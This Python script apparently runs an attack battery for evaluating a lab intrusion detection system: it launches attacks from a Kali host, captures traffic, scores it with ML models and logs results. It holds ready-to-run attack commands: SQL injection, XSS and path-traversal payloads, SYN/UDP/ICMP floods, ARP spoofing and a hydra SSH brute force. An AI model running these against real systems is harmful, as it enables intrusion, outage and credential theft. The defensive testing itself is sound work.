from __future__ import annotations

"""Controlled attack battery for thesis evaluation, recorded to the lab DB so
results show up on the dashboards (experiment_runs + inference_results).

Per scenario: capture a dedicated window on the target while kali runs the
attack, time feature-extraction -> inference -> threshold decision, persist to
the DB, optionally execute the response playbook (then release kali so the next
scenario is not blocked). Run from the control node with the live worker stopped.
"""

import csv
import json
import subprocess
import sys
import time
from datetime import datetime
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from ids_lab.core import config as cfg
from ids_lab.db import database as db
from ids_lab.response.playbook import execute_action
from ids_lab.db.experiment_store import upsert_experiment_run, patch_run
from ids_lab.detection.threshold_policy import apply_threshold_policy
from pipeline.pcap_to_features import convert_pcap_to_csv
from pipeline.run_inference import run_inference

TARGET_IP = "160.19.158.17"
KALI_IP = "160.19.158.50"
TARGET_HOST = "target-01"
KEY = "/home/ubuntu/.ssh/id_ed25519"
_OPTS = ["-i", KEY, "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
         "-o", "ConnectTimeout=8", "-o", "LogLevel=ERROR"]
SSH = ["ssh", *_OPTS]
SCP = ["scp", *_OPTS]
ANSIBLE_DIR = ROOT / "ansible"
OUT_DIR = ROOT / "data" / "battery"
OUT_DIR.mkdir(parents=True, exist_ok=True)

EXECUTE = True  # run review+respond playbooks for T2/T3 (then release kali)

# Web-attack payload loop (SQLi / XSS / path-traversal) executed on kali.
WEB_ATTACK = (
    f"for i in $(seq 1 60); do "
    f"curl -s -o /dev/null --max-time 2 \"http://{TARGET_IP}/?id=1%27+OR+%271%27=%271\"; "
    f"curl -s -o /dev/null --max-time 2 \"http://{TARGET_IP}/search?q=%3Cscript%3Ealert(1)%3C/script%3E\"; "
    f"curl -s -o /dev/null --max-time 2 \"http://{TARGET_IP}/index.php?p=../../../../etc/passwd\"; "
    f"done"
)
ARP_SPOOF = (
    "IF=$(ip route | awk '/default/{print $5; exit}'); "
    "GW=$(ip route | awk '/default/{print $3; exit}'); "
    f"sudo timeout 10 arpspoof -i \"$IF\" -t {TARGET_IP} \"$GW\" >/dev/null 2>&1 || true"
)

# name, expected family, kali command, capture seconds, execute?
SCENARIOS = [
    ("Benign-HTTP", "benign",
     f"for i in $(seq 1 10); do curl -s -o /dev/null --max-time 2 http://{TARGET_IP}/; sleep 1.2; done", 16, False),
    ("Recon-PortScan", "recon",
     f"sudo nmap -sS -T4 --top-ports 300 {TARGET_IP} >/dev/null 2>&1", 18, True),
    ("WebAttack-SQLi-XSS", "web_attack", WEB_ATTACK, 16, True),
    ("DoS-SYN_Flood", "dos",
     f"sudo timeout 10 hping3 -S -p 80 -i u800 {TARGET_IP} >/dev/null 2>&1", 13, True),
    ("DoS-UDP_Flood", "dos",
     f"sudo timeout 10 hping3 --udp -p 53 -i u800 {TARGET_IP} >/dev/null 2>&1", 13, True),
    ("DoS-ICMP_Flood", "dos",
     f"sudo timeout 10 hping3 -1 -i u800 {TARGET_IP} >/dev/null 2>&1", 13, True),
    ("BruteForce-SSH", "brute_force",
     "printf 'root\\nadmin\\n123456\\npassword\\ntoor\\nubuntu\\nletmein\\nqwerty\\n12345678\\nadmin123\\n' > /tmp/pw.txt; "
     f"hydra -l root -P /tmp/pw.txt -t 4 -f ssh://{TARGET_IP} >/dev/null 2>&1 || true", 28, True),
    ("ARP-Spoofing", "arp_spoofing", ARP_SPOOF, 14, True),
]


def ssh_run(host_ip, command, timeout=120):
    return subprocess.run(SSH + [f"ubuntu@{host_ip}", command], capture_output=True, text=True, timeout=timeout)


def release_kali():
    """Roll back any block on kali so the next scenario can attack again."""
    subprocess.run(
        ["ansible-playbook", "playbooks/release_mitigation.yml",
         "-e", f"target_host={TARGET_HOST} src_ip={KALI_IP}"],
        cwd=str(ANSIBLE_DIR), capture_output=True, text=True, timeout=120,
    )
    for m in db.list_active_mitigations(KALI_IP):
        db.mark_mitigation_released(m["id"], "released", "battery cleanup")


def run_scenario(name, expected, kali_cmd, cap_secs, execute):
    ts = datetime.now().strftime("%Y%m%d%H%M%S")
    run_id = f"live_target-{ts}"
    pcap_name = f"{run_id}.pcap"
    remote_pcap = f"/tmp/battery_{name}.pcap"
    local_pcap = OUT_DIR / f"{name}.pcap"

    cap_cmd = (f"sudo rm -f {remote_pcap}; "
               f"sudo timeout {cap_secs} tcpdump -i any -s0 -nn -w {remote_pcap} host {KALI_IP} 2>/dev/null; "
               f"sudo chmod 644 {remote_pcap}")
    cap = subprocess.Popen(SSH + [f"ubuntu@{TARGET_IP}", cap_cmd],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    try:
        ssh_run(KALI_IP, kali_cmd, timeout=cap_secs + 12)
    except subprocess.TimeoutExpired:
        pass
    try:
        cap.wait(timeout=cap_secs + 15)
    except subprocess.TimeoutExpired:
        cap.kill()
    subprocess.run(SCP + [f"ubuntu@{TARGET_IP}:{remote_pcap}", str(local_pcap)],
                   capture_output=True, text=True, timeout=60)
    if not local_pcap.exists() or local_pcap.stat().st_size < 60:
        return {"scenario": name, "expected": expected, "error": "no_pcap"}
    size = local_pcap.stat().st_size

    upsert_experiment_run({
        "run_id": run_id, "scenario": name, "src_ip": KALI_IP, "dst_ip": TARGET_IP,
        "pcap_file": pcap_name, "pcap_size_bytes": size,
    })

    csv_path = OUT_DIR / f"{name}.csv"
    t0 = time.perf_counter()
    convert_pcap_to_csv(str(local_pcap), str(csv_path), use_split=False)
    feat = time.perf_counter() - t0

    t1 = time.perf_counter()
    pred = run_inference(
        input_csv=str(csv_path),
        binary_model_path=str(cfg.BINARY_MODEL_PATH), binary_scaler_path=str(cfg.BINARY_SCALER_PATH),
        feature_cols_path=str(cfg.BINARY_FEATURE_COLS_PATH),
        multiclass_model_path=str(cfg.MULTICLASS_MODEL_PATH), multiclass_scaler_path=str(cfg.MULTICLASS_SCALER_PATH),
        multiclass_feature_cols_path=str(cfg.MULTICLASS_FEATURE_COLS_PATH),
        label_encoder_path=str(cfg.MULTICLASS_LABEL_ENCODER_PATH),
        multiclass_thresholds_path=str(cfg.MULTICLASS_THRESHOLDS_PATH),
    )
    infer = time.perf_counter() - t1

    pred_in = {
        "binary_decision": pred.get("binary_decision"),
        "binary_attack_confidence": pred.get("binary_attack_confidence"),
        "multiclass_label": pred.get("multiclass_label"),
        "multiclass_top1_label": pred.get("multiclass_top1_label"),
        "multiclass_confidence": pred.get("multiclass_confidence"),
        "multiclass_class_threshold": pred.get("multiclass_class_threshold"),
    }
    decision = apply_threshold_policy(pred_in, src_ip=KALI_IP)
    tier = decision.get("threshold_level")
    label = decision.get("pred_label")

    # main dashboard: inference_results
    inf_id = db.insert_inference({
        "pcap_file": pcap_name, "features_csv": str(csv_path),
        "flow_count": pred.get("n_windows"), "src_ip": KALI_IP, "dst_ip": TARGET_IP,
        "predicted_binary": pred.get("binary_decision"),
        "binary_confidence": pred.get("binary_attack_confidence"),
        "predicted_label": label, "multiclass_confidence": pred.get("multiclass_confidence"),
        "decision_level": tier, "top_window": pred.get("top_window"),
        "notes": pred.get("notes"), "status": "completed",
    })

    action_result = "none"
    review_status = respond_status = None
    if execute and tier in ("T2", "T3") and decision.get("playbook_id") not in (None, "none", "alert_only.yml"):
        try:
            rv = execute_action(inference_id=inf_id, action_type="review", src_ip=KALI_IP,
                                predicted_label=label, decision_level=tier, target_host=TARGET_HOST)
            review_status = rv.get("status")
            rs = execute_action(inference_id=inf_id, action_type="respond", src_ip=KALI_IP,
                                predicted_label=label, decision_level=tier, target_host=TARGET_HOST)
            respond_status = rs.get("status")
            action_result = respond_status
        finally:
            release_kali()

    # experiment dashboard: experiment_runs
    patch_run(run_id, {
        "predicted_binary": pred.get("binary_decision"),
        "predicted_label": label,
        "binary_confidence": pred.get("binary_attack_confidence"),
        "multiclass_confidence": pred.get("multiclass_confidence"),
        "threshold_level": tier, "decision_level": tier,
        "decision": decision.get("decision"), "playbook_id": decision.get("playbook_id"),
        "policy_reason": decision.get("policy_reason"),
        "feature_latency_sec": round(feat, 3), "inference_latency_sec": round(infer, 3),
        "detection_latency_sec": round(feat + infer, 3),
        "review_status": review_status, "respond_status": respond_status,
        "action_result": action_result, "run_status": "completed",
    })

    return {
        "scenario": name, "expected": expected, "pcap_kb": round(size / 1024, 1),
        "n_windows": pred.get("n_windows"), "binary": pred.get("binary_decision"),
        "binary_conf": round(float(pred.get("binary_attack_confidence") or 0), 4),
        "pred_label": label,
        "mc_conf": round(float(pred.get("multiclass_confidence") or 0), 4) if pred.get("multiclass_confidence") else None,
        "threshold": tier, "decision": decision.get("decision"),
        "playbook": decision.get("playbook_id"), "action_result": action_result,
        "feat_s": round(feat, 2), "infer_s": round(infer, 2), "detect_s": round(feat + infer, 2),
    }


def main():
    rows = []
    for name, expected, cmd, secs, execute in SCENARIOS:
        print(f"\n=== Scenario: {name} (expect {expected}, execute={execute}) ===", flush=True)
        try:
            r = run_scenario(name, expected, cmd, secs, execute)
        except Exception as exc:
            import traceback
            traceback.print_exc()
            r = {"scenario": name, "expected": expected, "error": f"{type(exc).__name__}: {exc}"}
        print("  ", json.dumps(r, ensure_ascii=False), flush=True)
        rows.append(r)

    out_csv = OUT_DIR / "battery_results.csv"
    fields = ["scenario", "expected", "pcap_kb", "n_windows", "binary", "binary_conf", "pred_label",
              "mc_conf", "threshold", "decision", "playbook", "action_result",
              "feat_s", "infer_s", "detect_s", "error"]
    with open(out_csv, "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=fields)
        w.writeheader()
        for r in rows:
            w.writerow({k: r.get(k) for k in fields})
    print(f"\n=== Saved {out_csv} ===")
    print(f"\n{'Scenario':<19}{'expect':<13}{'pred_label':<21}{'tier':<5}{'decision':<20}{'action':<10}{'detect_s':<9}")
    for r in rows:
        if r.get("error"):
            print(f"{r['scenario']:<19}{r['expected']:<13}ERROR: {r['error']}")
            continue
        print(f"{r['scenario']:<19}{r['expected']:<13}{str(r['pred_label']):<21}{str(r['threshold']):<5}"
              f"{str(r['decision']):<20}{str(r.get('action_result')):<10}{r['detect_s']:<9}")


if __name__ == "__main__":
    main()
